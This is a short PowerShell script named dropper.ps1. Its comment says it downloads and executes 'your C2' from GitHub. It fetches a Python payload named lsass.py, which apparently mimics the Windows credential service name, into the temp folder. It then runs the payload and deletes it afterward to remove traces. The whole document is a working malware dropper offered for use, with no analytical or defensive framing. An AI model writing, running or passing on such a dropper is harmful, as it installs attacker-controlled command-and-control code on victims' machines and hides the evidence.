# dropper.ps1 - downloads and executes your C2 from GitHub

$rawUrl = "https://raw.githubusercontent.com/agent3302/lsass.exe/main/lsass.py"
$tempPath = "$env:TEMP\lsass.py"

Invoke-WebRequest -Uri $rawUrl -OutFile $tempPath

# Run it if Python is installed
python $tempPath

# Optional: delete after execution
Remove-Item $tempPath -Force
